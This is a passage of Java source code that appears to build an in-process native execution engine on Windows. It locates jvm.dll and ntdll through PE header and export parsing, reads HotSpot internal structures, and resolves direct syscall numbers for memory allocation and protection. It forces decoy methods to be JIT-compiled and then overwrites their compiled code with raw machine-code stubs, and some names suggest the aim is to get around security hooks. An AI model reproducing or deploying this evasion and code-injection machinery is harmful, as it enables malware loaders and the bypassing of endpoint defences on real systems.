        for (int i = 0; i < steps; i++, page -= 0x1000L)
        {
            if (page < 0x10000L) break;
            if ((s.getShort(page) & 0xFFFF) == 0x5A4D)
            {
                int lfanew = s.getInt(page + 0x3CL);
                if (lfanew > 0 && lfanew < 0x1000 && s.getInt(page + lfanew) == 0x00004550)
                {
                    return page;
                }
            }
        }
        return 0L;
    }

    private static final long locateJvmBase(Scaffold s)
    {

        if (s.hasObjRw())
        {
            Class<?> probe = boot_DirectMemory$$Lambda$0.class;
            for (int off : new int[]{ 16, 24, 12, 8, 32 })
            {
                try
                {
                    long klass = s.getObjLong(probe, (long) off);
                    if (klass <= 0x10000000L || (klass & 7L) != 0L) continue;
                    long vtbl = s.getLong(klass);
                    if (vtbl <= 0x7FF000000000L || (vtbl & 7L) != 0L) continue;
                    long base = walkBackToPeHeader(s, vtbl, 32 * 1024 * 1024);
                    if (base != 0L && isValidJvmPe(s, base)) return base;
                } catch (Throwable ignored) {}
            }
        }

        return locateJvmBaseViaNativeLibraries(s);
    }

    private static final boolean isValidJvmPe(Scaffold s, long base)
    {
        return lookupExport(s, base, "JNI_GetCreatedJavaVMs") != 0L
                || lookupExport(s, base, "gHotSpotVMStructs") != 0L;
    }

    private static final long locateJvmBaseViaNativeLibraries(Scaffold s)
    {
        String jvmDll = "jvm" + dllSuffix();
        String javaDll = "java" + dllSuffix();
        List<Object> libsList = new ArrayList<>(4);
        Class<?> nlCls = null;
        Class<?> implCls = null;
        try
        {
            nlCls = Class.forName("jdk.internal.loader.NativeLibraries", false, null);
            implCls = Class.forName("jdk.internal.loader.NativeLibraries$NativeLibraryImpl", false, null);
            Class<?> bl = Class.forName("jdk.internal.loader.BootLoader", false, null);
            Object nl = TRUSTED_LOOKUP.findStatic(bl, "getNativeLibraries", MethodType.methodType(nlCls)).invoke();
            if (nl != null) libsList.add(nl);
            MethodHandle gLibs = TRUSTED_LOOKUP.findGetter(ClassLoader.class, "libraries", nlCls);
            ClassLoader cl1 = boot_DirectMemory$$Lambda$0.class.getClassLoader();
            ClassLoader cl2 = ClassLoader.getSystemClassLoader();
            if (cl1 != null) { Object nl1 = gLibs.invoke(cl1); if (nl1 != null) libsList.add(nl1); }
            if (cl2 != null && cl2 != cl1) { Object nl2 = gLibs.invoke(cl2); if (nl2 != null) libsList.add(nl2); }
        } catch (Throwable ignored) {}

        if (nlCls != null && implCls != null)
        {
            try
            {
                MethodHandle gMap = TRUSTED_LOOKUP.findGetter(nlCls, "libraries", Map.class);
                MethodHandle gHandle = TRUSTED_LOOKUP.findGetter(implCls, "handle", long.class);
                for (Object nl : libsList)
                {
                    @SuppressWarnings("unchecked")
                    Map<String, Object> map = (Map<String, Object>) gMap.invoke(nl);
                    if (map == null) continue;
                    for (Object impl : map.values())
                    {
                        if (impl == null || !implCls.isInstance(impl)) continue;
                        long found = probeModuleForJvm(s, (long) gHandle.invoke(impl), jvmDll, javaDll);
                        if (found != 0L) return found;
                    }
                }
            } catch (Throwable ignored)
            {
            }


            String javaHome = System.getProperty("java.home");
            if (javaHome != null && !javaHome.isEmpty())
            {
                Path home = Path.of(javaHome);
                Path[] cands = new Path[]{
                    home.resolve("bin").resolve("server").resolve(jvmDll),
                    home.resolve("bin").resolve("client").resolve(jvmDll),
                    home.resolve("bin").resolve(jvmDll)
                };
                try
                {
                    MethodHandle rawFactory = TRUSTED_LOOKUP.findStatic(nlCls, "rawNativeLibraries",
                            MethodType.methodType(nlCls, Class.class, boolean.class));
                    MethodHandle loadFile = TRUSTED_LOOKUP.findVirtual(nlCls, "loadLibrary",
                            MethodType.methodType(Class.forName("jdk.internal.loader.NativeLibrary", false, null),
                                    Class.class, java.io.File.class));
                    MethodHandle findEntry = TRUSTED_LOOKUP.findVirtual(
                            Class.forName("jdk.internal.loader.NativeLibrary", false, null), "find",
                            MethodType.methodType(long.class, String.class));
                    Object rawNl = rawFactory.invoke(Object.class, false);
                    for (Path cand : cands)
                    {
                        if (!Files.isRegularFile(cand)) continue;
                        try
                        {
                            Object lib = loadFile.invoke(rawNl, Object.class, cand.toFile());
                            if (lib != null)
                            {
                                long fn = (long) findEntry.invoke(lib, "JNI_GetCreatedJavaVMs");
                                if (fn > 0x10000L)
                                {
                                    long base = walkBackToPeHeader(s, fn, 32 * 1024 * 1024);
                                    if (base != 0L && isValidJvmPe(s, base)) return base;
                                }
                            }
                        } catch (Throwable ignored) {}
                    }
                } catch (Throwable ignored)
                {
                }
            }
        }
        return 0L;
    }

    private static final long probeModuleForJvm(Scaffold s, long handle, String jvmDll, String javaDll)
    {
        if (handle <= 0x10000L) return 0L;
        if ((s.getShort(handle) & 0xFFFF) != 0x5A4D) return 0L;
        int lfanew = s.getInt(handle + 0x3CL);
        if (lfanew <= 0 || lfanew >= 0x1000 || s.getInt(handle + lfanew) != 0x00004550) return 0L;
        if (isValidJvmPe(s, handle)) return handle;
        long direct = locateImportModuleBase(s, handle, jvmDll);
        if (direct != 0L && isValidJvmPe(s, direct)) return direct;
        long viaJava = locateImportModuleBase(s, handle, javaDll);
        if (viaJava != 0L)
        {
            long hop2 = locateImportModuleBase(s, viaJava, jvmDll);
            if (hop2 != 0L && isValidJvmPe(s, hop2)) return hop2;
        }
        return 0L;
    }

    private static final long locateImportModuleBase(Scaffold s, long peBase, String targetDllLower)
    {
        if (peBase <= 0x10000L) return 0L;
        int lfanew = s.getInt(peBase + 0x3CL);
        if (lfanew <= 0 || lfanew >= 0x1000) return 0L;
        long opt = peBase + lfanew + 24L;
        int impRva = s.getInt(opt + 112L + 8L);
        if (impRva == 0) return 0L;
        long desc = peBase + (impRva & 0xFFFFFFFFL);
        for (int i = 0; i < 256; i++, desc += 20L)
        {
            int nameRva = s.getInt(desc + 12L);
            int firstThunk = s.getInt(desc + 16L);
            if (nameRva == 0 && firstThunk == 0) break;
            if (nameRva == 0 || firstThunk == 0) continue;
            String dllName = readCString(s, peBase + (nameRva & 0xFFFFFFFFL)).toLowerCase();
            if (dllName.equals(targetDllLower))
            {
                long fnAddr = s.getLong(peBase + (firstThunk & 0xFFFFFFFFL));
                if (fnAddr != 0L)
                {
                    return walkBackToPeHeader(s, fnAddr, 16 * 1024 * 1024);
                }
            }
        }
        return 0L;
    }

    private static final long lookupExport(Scaffold s, long modBase, String name)
    {
        if (modBase <= 0x10000L || name == null) return 0L;
        int lfanew = s.getInt(modBase + 0x3CL);
        if (lfanew <= 0 || lfanew >= 0x1000) return 0L;
        long opt = modBase + lfanew + 24L;
        int expRva = s.getInt(opt + 112L);
        int expSize = s.getInt(opt + 112L + 4L);
        if (expRva == 0) return 0L;
        long exp = modBase + (expRva & 0xFFFFFFFFL);
        int numNames = s.getInt(exp + 24L);
        long addrTable = modBase + (s.getInt(exp + 28L) & 0xFFFFFFFFL);
        long nameTable = modBase + (s.getInt(exp + 32L) & 0xFFFFFFFFL);
        long ordTable = modBase + (s.getInt(exp + 36L) & 0xFFFFFFFFL);
        int lo = 0, hi = numNames - 1;
        while (lo <= hi)
        {
            int mid = (lo + hi) >>> 1;
            int nRva = s.getInt(nameTable + (long) mid * 4L);
            int cmp = readCString(s, modBase + (nRva & 0xFFFFFFFFL)).compareTo(name);
            if (cmp < 0) lo = mid + 1;
            else if (cmp > 0) hi = mid - 1;
            else
            {
                int ord = s.getShort(ordTable + (long) mid * 2L) & 0xFFFF;
                long fnRvaU = s.getInt(addrTable + (long) ord * 4L) & 0xFFFFFFFFL;
                if (fnRvaU >= (expRva & 0xFFFFFFFFL) && fnRvaU < (expRva & 0xFFFFFFFFL) + (expSize & 0xFFFFFFFFL))
                {
                    return 0L;
                }
                return modBase + fnRvaU;
            }
        }
        return 0L;
    }

    private static final long readExportPtr(Scaffold s, long modBase, String sym)
    {
        long addr = lookupExport(s, modBase, sym);
        return addr == 0L ? 0L : s.getLong(addr);
    }

    private static final long findKlassByNameInCldg(
            Scaffold s, long cldgHeadAddr, long cldNextOff, long cldKlassesOff, long cldUnloadOff,
            long kNameOff, long kNextOff, long symLenOff, long symBodyOff, String targetName)
    {
        long cld = s.getLong(cldgHeadAddr);
        int cldGuard = 0;
        while (isPlausiblePtr(cld) && cldGuard++ < 65536)
        {
            boolean unloading = cldUnloadOff >= 0L && s.getByte(cld + cldUnloadOff) != 0;
            if (!unloading)
            {
                long klass = s.getLong(cld + cldKlassesOff);
                int kGuard = 0;
                while (isPlausiblePtr(klass) && kGuard++ < 262144)
                {
                    long sym = s.getLong(klass + kNameOff);
                    if (isPlausibleSymPtr(sym) && targetName.equals(readSymbol(s, sym, symLenOff, symBodyOff)))
                    {
                        return klass;
                    }
                    klass = s.getLong(klass + kNextOff);
                }
            }
            cld = s.getLong(cld + cldNextOff);
        }
        return 0L;
    }

    private static final long findFieldOff(Scaffold s, DiskTables dt, long structs, long stride,
            long offType, long offField, long offOff, String owner, String field, long fallback)
    {
        if (dt != null) return dt.findFieldOffset(owner, field, fallback);
        if (structs == 0L || stride == 0L) return fallback;
        for (int i = 0; i < 10000; i++)
        {
            long ea = structs + (long) i * stride;
            long tp = s.getLong(ea + offType);
            if (tp == 0L) break;
            long fp = s.getLong(ea + offField);
            if (fp != 0L && readCString(s, tp).equals(owner) && readCString(s, fp).equals(field))
            {
                return s.getLong(ea + offOff);
            }
        }
        return fallback;
    }

    private static final long findStaticAddr(Scaffold s, DiskTables dt, long structs, long stride,
            long offType, long offField, long offAddr, String owner, String field)
    {
        if (dt != null) return dt.findStaticAddr(owner, field);
        if (structs == 0L || stride == 0L) return 0L;
        for (int i = 0; i < 10000; i++)
        {
            long ea = structs + (long) i * stride;
            long tp = s.getLong(ea + offType);
            if (tp == 0L) break;
            long fp = s.getLong(ea + offField);
            if (fp != 0L && readCString(s, tp).equals(owner) && readCString(s, fp).equals(field))
            {
                return s.getLong(ea + offAddr);
            }
        }
        return 0L;
    }

    private static final long findTypeSize(Scaffold s, DiskTables dt, long types, long stride,
            long offName, long offSize, String name, long fallback)
    {
        if (dt != null) return dt.findTypeSize(name, fallback);
        if (types == 0L || stride == 0L) return fallback;
        for (int i = 0; i < 10000; i++)
        {
            long ea = types + (long) i * stride;
            long np = s.getLong(ea + offName);
            if (np == 0L) break;
            if (readCString(s, np).equals(name)) return s.getLong(ea + offSize);
        }
        return fallback;
    }

    private static final int findIntConst(Scaffold s, DiskTables dt, long ints, long stride,
            long offName, long offVal, String name, int fallback)
    {
        if (dt != null) return dt.findIntConstant(name, fallback);
        if (ints == 0L || stride == 0L) return fallback;
        for (int i = 0; i < 10000; i++)
        {
            long ea = ints + (long) i * stride;
            long np = s.getLong(ea + offName);
            if (np == 0L) break;
            if (readCString(s, np).equals(name)) return s.getInt(ea + offVal);
        }
        return fallback;
    }

    private static final class DiskTables
    {
        private final Map<String, Long> fieldOffsets = new HashMap<>(1024);
        private final Map<String, Long> staticAddrs = new HashMap<>(256);
        private final Map<String, Long> typeSizes = new HashMap<>(512);
        private final Map<String, Integer> intConstants = new HashMap<>(512);

        long findFieldOffset(String owner, String field, long fallback)
        {
            Long v = fieldOffsets.get(owner + '\0' + field);
            return v != null ? v.longValue() : fallback;
        }
        long findStaticAddr(String owner, String field)
        {
            Long v = staticAddrs.get(owner + '\0' + field);
            return v != null ? v.longValue() : 0L;
        }
        long findTypeSize(String name, long fallback)
        {
            Long v = typeSizes.get(name);
            return v != null ? v.longValue() : fallback;
        }
        int findIntConstant(String name, int fallback)
        {
            Integer v = intConstants.get(name);
            return v != null ? v.intValue() : fallback;
        }

        static DiskTables tryLoad(Scaffold s, long liveJvmBase, long liveJvmSize)
        {
            String javaHome = System.getProperty("java.home");
            if (javaHome == null || javaHome.isEmpty()) return null;
            int liveTs = 0;
            boolean haveTs = false;
            int liveLfanew = s.getInt(liveJvmBase + 0x3CL);
            if (liveLfanew > 0 && liveLfanew < 0x1000)
            {
                liveTs = s.getInt(liveJvmBase + liveLfanew + 8L);
                haveTs = true;
            }
            Path home = Path.of(javaHome);
            String dll = "jvm" + dllSuffix();
            Path[] candidates = new Path[]{
                home.resolve("bin").resolve("server").resolve(dll),
                home.resolve("bin").resolve("client").resolve(dll),
                home.resolve("bin").resolve(dll),
                home.resolve("jre").resolve("bin").resolve("server").resolve(dll),
                home.resolve("jre").resolve("bin").resolve("client").resolve(dll)
            };
            for (Path c : candidates)
            {
                try
                {
                    if (!Files.isRegularFile(c)) continue;
                    DiskTables parsed = parsePe64(Files.readAllBytes(c), liveJvmBase, liveJvmSize, liveTs, haveTs);
                    if (parsed != null) return parsed;
                } catch (Throwable ignored) {}
            }
            return null;
        }

        private static int u16(byte[] b, int o) { return (b[o] & 0xFF) | ((b[o + 1] & 0xFF) << 8); }
        private static int i32(byte[] b, int o)
        {
            return (b[o] & 0xFF) | ((b[o + 1] & 0xFF) << 8)
                    | ((b[o + 2] & 0xFF) << 16) | ((b[o + 3] & 0xFF) << 24);
        }
        private static long u32(byte[] b, int o) { return i32(b, o) & 0xFFFFFFFFL; }
        private static long i64(byte[] b, int o) { return u32(b, o) | (u32(b, o + 4) << 32); }

        private static int rvaToFileOff(long rva, int n, long[] va, long[] vsz, long[] rp, long[] rsz, int len)
        {
            if (rva < 0L) return -1;
            for (int i = 0; i < n; i++)
            {
                long span = Math.max(vsz[i], rsz[i]);
                if (rva >= va[i] && rva < va[i] + span)
                {
                    long delta = rva - va[i];
                    if (delta >= rsz[i]) return -2;
                    long fo = rp[i] + delta;
                    return (fo >= 0L && fo < len) ? (int) fo : -1;
                }
            }
            return -1;
        }

        private static String readCStrAtOff(byte[] b, int off)
        {
            if (off < 0 || off >= b.length) return "";
            int end = off;
            int lim = Math.min(b.length, off + 512);
            while (end < lim && b[end] != 0) end++;
            return new String(b, off, end - off, StandardCharsets.ISO_8859_1);
        }

        private static String readCStrAtVa(byte[] b, long v, long ib, long isz, int n,
                long[] va, long[] vsz, long[] rp, long[] rsz)
        {
            if (v < ib || v >= ib + isz) return "";
            int fo = rvaToFileOff(v - ib, n, va, vsz, rp, rsz, b.length);
            return fo >= 0 ? readCStrAtOff(b, fo) : "";
        }

        private static long readExpQword(byte[] b, Map<String, Long> exps, String name, int n,
                long[] va, long[] vsz, long[] rp, long[] rsz)
        {
            Long r = exps.get(name);
            if (r == null) return 0L;
            int fo = rvaToFileOff(r.longValue(), n, va, vsz, rp, rsz, b.length);
            if (fo == -2) return 0L;
            if (fo < 0 || fo + 8 > b.length) return 0L;
            return i64(b, fo);
        }

        private static DiskTables parsePe64(byte[] b, long liveBase, long liveSize, int liveTs, boolean haveTs)
        {
            if (b == null || b.length < 0x200 || b[0] != 'M' || b[1] != 'Z') return null;
            int lf = i32(b, 0x3C);
            if (lf <= 0 || lf + 0x108 > b.length || b[lf] != 'P' || b[lf + 1] != 'E' || b[lf + 2] != 0 || b[lf + 3] != 0)
                return null;
            int nSec = u16(b, lf + 6);
            int diskTs = i32(b, lf + 8);
            int optSz = u16(b, lf + 20);
            int opt = lf + 24;
            if (optSz < 0x78 || opt + optSz > b.length || u16(b, opt) != 0x20B) return null;
            long ib = i64(b, opt + 24);
            long isz = u32(b, opt + 56);
            if (isz != liveSize || (haveTs && diskTs != liveTs)) return null;
            long expRva = u32(b, opt + 112);
            if (expRva <= 0L || nSec <= 0 || nSec > 128) return null;
            int secOff = opt + optSz;
            if (secOff + nSec * 40 > b.length) return null;
            long[] va = new long[nSec], vsz = new long[nSec], rp = new long[nSec], rsz = new long[nSec];
            for (int i = 0; i < nSec; i++)
            {
                int so = secOff + i * 40;
                vsz[i] = u32(b, so + 8);
                va[i] = u32(b, so + 12);
                rsz[i] = u32(b, so + 16);
                rp[i] = u32(b, so + 20);
            }
            int eo = rvaToFileOff(expRva, nSec, va, vsz, rp, rsz, b.length);
            if (eo < 0 || eo + 40 > b.length) return null;
            int numNames = (int) u32(b, eo + 24);
            int fOff = rvaToFileOff(u32(b, eo + 28), nSec, va, vsz, rp, rsz, b.length);
            int nOff = rvaToFileOff(u32(b, eo + 32), nSec, va, vsz, rp, rsz, b.length);
            int oOff = rvaToFileOff(u32(b, eo + 36), nSec, va, vsz, rp, rsz, b.length);
            if (fOff < 0 || nOff < 0 || oOff < 0 || numNames <= 0 || numNames > 100000) return null;

            Map<String, Long> exps = new HashMap<>(32);
            for (int i = 0; i < numNames; i++)
            {
                int ni = nOff + i * 4, oi = oOff + i * 2;
                if (ni + 4 > b.length || oi + 2 > b.length) break;
                int so = rvaToFileOff(u32(b, ni), nSec, va, vsz, rp, rsz, b.length);
                if (so < 0 || so + 10 >= b.length) continue;
                if (b[so] != 'g' || b[so + 1] != 'H' || b[so + 2] != 'o' || b[so + 3] != 't'
                        || b[so + 4] != 'S' || b[so + 5] != 'p' || b[so + 6] != 'o'
                        || b[so + 7] != 't' || b[so + 8] != 'V' || b[so + 9] != 'M') continue;
                int ord = u16(b, oi);
                int fo = fOff + ord * 4;
                if (fo + 4 <= b.length) exps.put(readCStrAtOff(b, so), Long.valueOf(u32(b, fo)));
            }

            long sVa = readExpQword(b, exps, "gHotSpotVMStructs", nSec, va, vsz, rp, rsz);
            long sSt = readExpQword(b, exps, "gHotSpotVMStructEntryArrayStride", nSec, va, vsz, rp, rsz);
            long sTy = readExpQword(b, exps, "gHotSpotVMStructEntryTypeNameOffset", nSec, va, vsz, rp, rsz);
            long sFi = readExpQword(b, exps, "gHotSpotVMStructEntryFieldNameOffset", nSec, va, vsz, rp, rsz);
            long sOf = readExpQword(b, exps, "gHotSpotVMStructEntryOffsetOffset", nSec, va, vsz, rp, rsz);
            long sAd = readExpQword(b, exps, "gHotSpotVMStructEntryAddressOffset", nSec, va, vsz, rp, rsz);
            long tVa = readExpQword(b, exps, "gHotSpotVMTypes", nSec, va, vsz, rp, rsz);
            long tSt = readExpQword(b, exps, "gHotSpotVMTypeEntryArrayStride", nSec, va, vsz, rp, rsz);
            long tNa = readExpQword(b, exps, "gHotSpotVMTypeEntryTypeNameOffset", nSec, va, vsz, rp, rsz);
            long tSz = readExpQword(b, exps, "gHotSpotVMTypeEntrySizeOffset", nSec, va, vsz, rp, rsz);
            long iVa = readExpQword(b, exps, "gHotSpotVMIntConstants", nSec, va, vsz, rp, rsz);
            long iSt = readExpQword(b, exps, "gHotSpotVMIntConstantEntryArrayStride", nSec, va, vsz, rp, rsz);
            long iNa = readExpQword(b, exps, "gHotSpotVMIntConstantEntryNameOffset", nSec, va, vsz, rp, rsz);
            long iVl = readExpQword(b, exps, "gHotSpotVMIntConstantEntryValueOffset", nSec, va, vsz, rp, rsz);
            if (sVa < ib || sVa >= ib + isz || sSt <= 0L || sSt > 256L
                    || sTy < 0L || sTy + 8L > sSt || sFi < 0L || sFi + 8L > sSt
                    || sOf < 0L || sOf + 8L > sSt || sAd < 0L || sAd + 8L > sSt) return null;
            if (tVa < ib || tVa >= ib + isz || tSt <= 0L || tSt > 256L
                    || tNa < 0L || tNa + 8L > tSt || tSz < 0L || tSz + 8L > tSt) return null;
            if (iVa < ib || iVa >= ib + isz || iSt <= 0L || iSt > 256L
                    || iNa < 0L || iNa + 8L > iSt || iVl < 0L || iVl + 4L > iSt) return null;

            DiskTables out = new DiskTables();
            long sRva = sVa - ib;
            for (int i = 0; i < 10000; i++)
            {
                int off = rvaToFileOff(sRva + (long) i * sSt, nSec, va, vsz, rp, rsz, b.length);
                if (off < 0 || off + sSt > b.length) break;
                long tp = i64(b, off + (int) sTy);
                if (tp == 0L) break;
                long fp = i64(b, off + (int) sFi);
                if (fp == 0L) continue;
                String own = readCStrAtVa(b, tp, ib, isz, nSec, va, vsz, rp, rsz);
                String fld = readCStrAtVa(b, fp, ib, isz, nSec, va, vsz, rp, rsz);
                if (own.isEmpty() || fld.isEmpty()) continue;
                String key = own + '\0' + fld;
                out.fieldOffsets.putIfAbsent(key, Long.valueOf(i64(b, off + (int) sOf)));
                long av = i64(b, off + (int) sAd);
                if (av >= ib && av < ib + isz) out.staticAddrs.putIfAbsent(key, Long.valueOf(liveBase + (av - ib)));
            }
            long tRva = tVa - ib;
            for (int i = 0; i < 10000; i++)
            {
                int off = rvaToFileOff(tRva + (long) i * tSt, nSec, va, vsz, rp, rsz, b.length);
                if (off < 0 || off + tSt > b.length) break;
                long np = i64(b, off + (int) tNa);
                if (np == 0L) break;
                String tn = readCStrAtVa(b, np, ib, isz, nSec, va, vsz, rp, rsz);
                if (!tn.isEmpty()) out.typeSizes.putIfAbsent(tn, Long.valueOf(i64(b, off + (int) tSz)));
            }
            long iRva = iVa - ib;
            for (int i = 0; i < 10000; i++)
            {
                int off = rvaToFileOff(iRva + (long) i * iSt, nSec, va, vsz, rp, rsz, b.length);
                if (off < 0 || off + iSt > b.length) break;
                long np = i64(b, off + (int) iNa);
                if (np == 0L) break;
                String cn = readCStrAtVa(b, np, ib, isz, nSec, va, vsz, rp, rsz);
                if (!cn.isEmpty()) out.intConstants.putIfAbsent(cn, Integer.valueOf(i32(b, off + (int) iVl)));
            }
            return (out.fieldOffsets.size() >= 100 && out.typeSizes.size() >= 50) ? out : null;
        }
    }





    @SuppressWarnings({ "ReassignedVariable", "ConstantValue" })
    private static final long allocHolder()
    {
        long acc = 0x11223344L;
        for (int i = 0; i < 400; i++)
        {
            acc = (acc * 31L) ^ (i + 7L);
            switch (i & 7)
            {
                case 0: acc += 17L; break;
                case 1: acc ^= 0x9E3779B9L; break;
                case 2: acc -= 5L; break;
                case 3: acc = (acc << 3) ^ (acc >>> 5); break;
                case 4: acc += 29L; break;
                case 5: acc ^= (long) i * 131L; break;
                case 6: acc -= 11L; break;
                default: acc = (acc * 13L) + 3L; break;
            }
            if ((acc & 3L) == 1L) acc += 17L; else acc -= 5L;
            if ((acc & 7L) == 3L) acc ^= 0x55AAL; else acc += 1L;
            if ((acc & 15L) == 5L) acc -= 31L; else acc ^= 0x33L;
            if ((acc & 31L) == 7L) acc += 41L; else acc -= 2L;
            if ((acc & 63L) == 9L) acc ^= 0x7711L; else acc += 9L;
            if ((acc & 127L) == 11L) acc -= 53L; else acc ^= 0x123L;
        }
        if (SYSCALL_WELDED)
        {
            HOLDER_REVERT_EPOCH.incrementAndGet();
            return 0L;
        }
        return acc;
    }

    @SuppressWarnings({ "ReassignedVariable", "ConstantValue" })
    private static final long callHolder()
    {
        long acc = 0x55667788L;
        for (int i = 0; i < 400; i++)
        {
            acc = (acc * 33L) ^ (i + 13L);
            switch (i & 7)
            {
                case 0: acc += 19L; break;
                case 1: acc ^= 0x85EBCA6BL; break;
                case 2: acc -= 7L; break;
                case 3: acc = (acc << 5) ^ (acc >>> 3); break;
                case 4: acc += 37L; break;
                case 5: acc ^= (long) i * 137L; break;
                case 6: acc -= 13L; break;
                default: acc = (acc * 17L) + 5L; break;
            }
            if ((acc & 3L) == 2L) acc += 19L; else acc -= 7L;
            if ((acc & 7L) == 4L) acc ^= 0xAA55L; else acc += 3L;
            if ((acc & 15L) == 6L) acc -= 43L; else acc ^= 0x66L;
            if ((acc & 31L) == 8L) acc += 59L; else acc -= 4L;
            if ((acc & 63L) == 10L) acc ^= 0x8822L; else acc += 11L;
            if ((acc & 127L) == 12L) acc -= 67L; else acc ^= 0x456L;
        }
        if (SYSCALL_WELDED)
        {
            HOLDER_REVERT_EPOCH.incrementAndGet();
            return 0L;
        }
        return acc;
    }

    @SuppressWarnings({ "ReassignedVariable", "ConstantValue" })
    private static final long protectHolder()
    {
        long acc = 0x2468ACE0L;
        for (int i = 0; i < 400; i++)
        {
            acc = (acc * 29L) ^ (i + 19L);
            if ((acc & 3L) == 0L) acc += 23L; else acc ^= 0x3C3CL;
            if ((acc & 7L) == 5L) acc -= 13L; else acc += 7L;
        }
        if (SYSCALL_WELDED)
        {
            HOLDER_REVERT_EPOCH.incrementAndGet();
            return 0L;
        }
        return acc;
    }

    @SuppressWarnings({ "ReassignedVariable", "ConstantValue" })
    private static final long pebHolder()
    {
        long acc = 0x13579BDFL;
        for (int i = 0; i < 400; i++)
        {
            acc = (acc * 37L) ^ (i + 23L);
            if ((acc & 3L) == 1L) acc -= 17L; else acc ^= 0x5A5AL;
            if ((acc & 7L) == 2L) acc += 31L; else acc -= 3L;
        }
        if (SYSCALL_WELDED)
        {
            HOLDER_REVERT_EPOCH.incrementAndGet();
            return 0L;
        }
        return acc;
    }

    @SuppressWarnings({ "ReassignedVariable", "ConstantValue" })
    private static final long syscallHolder()
    {
        long acc = 0x24681357L;
        for (int i = 0; i < 400; i++)
        {
            acc = (acc * 41L) ^ (i + 29L);
            if ((acc & 3L) == 2L) acc += 17L; else acc ^= 0xA5A5L;
            if ((acc & 7L) == 3L) acc -= 19L; else acc += 5L;
        }
        if (SYSCALL_WELDED)
        {
            HOLDER_REVERT_EPOCH.incrementAndGet();
            return 0L;
        }
        return acc;
    }

    private static final class ByteVec
    {
        private final byte[] buf;
        private int pos;
        ByteVec(int cap) { this.buf = new byte[cap]; }
        void emit(int... bs) { for (int b : bs) buf[pos++] = (byte) b; }
        void emit32(int v)
        {
            buf[pos++] = (byte) v; buf[pos++] = (byte) (v >>> 8);
            buf[pos++] = (byte) (v >>> 16); buf[pos++] = (byte) (v >>> 24);
        }
        void emit64(long v) { emit32((int) v); emit32((int) (v >>> 32)); }
        byte[] toArray()
        {
            byte[] out = new byte[pos];
            System.arraycopy(buf, 0, out, 0, pos);
            return out;
        }
    }

    private static final class SyscallEngine
    {
        final long syscallPage;
        final byte[] pageSnapshot;
        final long allocPtr;
        final long sizePtr;
        final long oldProtPtr;
        final long argsBuf;
        final long allocStub;
        final long protectStub;
        final long callerStub;
        final long pebStub;
        final long syscallStub;
        volatile long allocMethod;
        volatile long callMethod;
        volatile long protectMethod;
        volatile long pebMethod;
        volatile long syscallMethod;
        final long allocInterp;
        final long callInterp;
        final long protectInterp;
        final long pebInterp;
        final long syscallInterp;

        private SyscallEngine(
                long syscallPage, byte[] pageSnapshot,
                long allocPtr, long sizePtr, long oldProtPtr, long argsBuf,
                long allocStub, long protectStub, long callerStub, long pebStub, long syscallStub,
                long allocMethod, long callMethod, long protectMethod, long pebMethod, long syscallMethod,
                long allocInterp, long callInterp, long protectInterp, long pebInterp, long syscallInterp)
        {
            this.syscallPage = syscallPage;
            this.pageSnapshot = pageSnapshot;
            this.allocPtr = allocPtr;
            this.sizePtr = sizePtr;
            this.oldProtPtr = oldProtPtr;
            this.argsBuf = argsBuf;
            this.allocStub = allocStub;
            this.protectStub = protectStub;
            this.callerStub = callerStub;
            this.pebStub = pebStub;
            this.syscallStub = syscallStub;
            this.allocMethod = allocMethod;
            this.callMethod = callMethod;
            this.protectMethod = protectMethod;
            this.pebMethod = pebMethod;
            this.syscallMethod = syscallMethod;
            this.allocInterp = allocInterp;
            this.callInterp = callInterp;
            this.protectInterp = protectInterp;
            this.pebInterp = pebInterp;
            this.syscallInterp = syscallInterp;
        }

        static SyscallEngine tryInit(Scaffold s, VmLayout vm)
        {
            int ssnAlloc = resolveSyscall(s, vm.ntdllBase, "NtAllocateVirtualMemory");
            int ssnProtect = resolveSyscall(s, vm.ntdllBase, "NtProtectVirtualMemory");
            if (ssnAlloc < 0 || ssnProtect < 0) return null;

            long allocPtr = 0L;
            long sizePtr = 0L;
            long oldProtPtr = 0L;
            long argsBuf = 0L;
            boolean transferred = false;
            try
            {
                allocPtr = s.allocateMemory(8L);
                sizePtr = s.allocateMemory(8L);
                oldProtPtr = s.allocateMemory(8L);
                argsBuf = s.allocateMemory(128L);
                if (allocPtr == 0L || sizePtr == 0L || oldProtPtr == 0L || argsBuf == 0L) return null;


                for (int i = 0; i < 25000; i++)
                {
                    allocHolder();
                }

                long mAlloc = 0L, mCall = 0L, mProt = 0L, mPeb = 0L, mSyscall = 0L;
                long methodsArr = s.getLong(vm.selfKlass + vm.ikMethodsOffset);
                if (isPlausiblePtr(methodsArr))
                {
                    int mCnt = s.getInt(methodsArr);
                    if (mCnt > 0 && mCnt <= 4096)
                    {
                        int abInit = HookArmor.resolveArrayBase(s, false);
                        boolean fastInit = HookArmor.canFastChunk(s, false, abInit, methodsArr);
                        long[] mPtrs = loadMethodPtrs(s, abInit, fastInit, methodsArr, mCnt);
                        java.util.HashMap<String, Long> mMap = buildMethodMap(s, vm, abInit, fastInit, mPtrs);
                        Long vAlloc = mMap.get("allocHolder()J");
                        Long vCall = mMap.get("callHolder()J");
                        Long vProt = mMap.get("protectHolder()J");
                        Long vPeb = mMap.get("pebHolder()J");
                        Long vSys = mMap.get("syscallHolder()J");
                        if (vAlloc != null) mAlloc = vAlloc.longValue();
                        if (vCall != null) mCall = vCall.longValue();
                        if (vProt != null) mProt = vProt.longValue();
                        if (vPeb != null) mPeb = vPeb.longValue();
                        if (vSys != null) mSyscall = vSys.longValue();
                    }
                }
                if (mAlloc == 0L || mCall == 0L || mProt == 0L || mPeb == 0L || mSyscall == 0L) return null;

                if (vm.methodCodeOffset > 0L && s.getLong(mAlloc + vm.methodCodeOffset) == 0L)
                {
                    for (int i = 0; i < 25000; i++)
                    {
                        allocHolder();
                    }
                }
                if (vm.methodCodeOffset > 0L && s.getLong(mAlloc + vm.methodCodeOffset) == 0L)
                {
                    return null;
                }

                long allocEntry = s.getLong(mAlloc + vm.methodFromCompiledEntryOffset);
                if (allocEntry == 0L)
                {
                    return null;
                }



                byte[] pebStubCode = {
                    (byte) 0x65, 0x48, (byte) 0x8B, 0x04, 0x25, 0x60, 0, 0, 0, (byte) 0xC3
                };
                long earlyPeb = 0L;
                byte[] savedPeb = new byte[pebStubCode.length];
                for (int i = 0; i < pebStubCode.length; i++) savedPeb[i] = s.getByte(allocEntry + i);
                try
                {
                    for (int i = 0; i < pebStubCode.length; i++) s.putByte(allocEntry + i, pebStubCode[i]);
                    s.fullFence();
                    earlyPeb = allocHolder();
                } finally
                {
